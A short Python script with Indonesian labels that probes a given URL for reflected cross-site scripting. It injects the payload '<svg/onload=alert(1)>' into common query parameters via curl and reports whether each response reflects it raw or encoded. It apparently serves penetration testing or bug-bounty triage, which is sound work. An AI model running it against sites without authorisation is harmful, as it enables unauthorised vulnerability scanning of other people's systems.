#!/usr/bin/env python3
"""Verdict refleksi: mentah / encode HTML / encode URL / encode ganda / tidak reflect."""
import re, subprocess, sys, urllib.parse

M = "<svg/onload=alert(1)>"
RAW = re.compile(r"<svg/onload=alert\(1\)>", re.I)
ENT = re.compile(r"&lt;svg/onload=alert\(1\)&gt;", re.I)
U2 = re.compile(r"%253Csvg%252Fonload%253Dalert%25281%2529%253E", re.I)
U1 = re.compile(r"%3Csvg%2Fonload%3Dalert%281%29%3E", re.I)


def verdict(t):
    if RAW.search(t): return "XSS-MENTAH"
    if ENT.search(t): return "ENCODE-HTML"
    if U2.search(t): return "ENCODE-2X"
    if U1.search(t): return "ENCODE-URL"
    return "TIDAK-REFLECT"


def main():
    if len(sys.argv) < 2:
        print("pakai: xssverdict.py <url> [param ...]"); return 2
    url = sys.argv[1]
    params = sys.argv[2:] or ["keyword", "q", "search", "s", "code", "category",
                              "redirect_to", "id", "page", "next", "return"]
    mentah = 0
    for p in params:
        u = url.split("?")[0] + "?" + urllib.parse.urlencode({p: M})
        r = subprocess.run(["curl", "-sS", "-m", "15", "-o", "-", "-w", "\n@@%{http_code}", u],
                           capture_output=True, text=True)
        body, _, code = r.stdout.rpartition("@@")
        v = verdict(body)
        if v == "XSS-MENTAH":
            mentah += 1
        print(f"{p:12} {code.strip():>4} {v}")
        if v == "XSS-MENTAH":
            i = body.find("<svg/onload")
            print("   ctx:", body[max(0, i - 70):i + 45].replace("\n", " "))
    print("---")
    print("mentah:", mentah, "| ENCODE-2X/HTML = refleksi mati, jangan diklaim XSS")
    return 0


sys.exit(main())
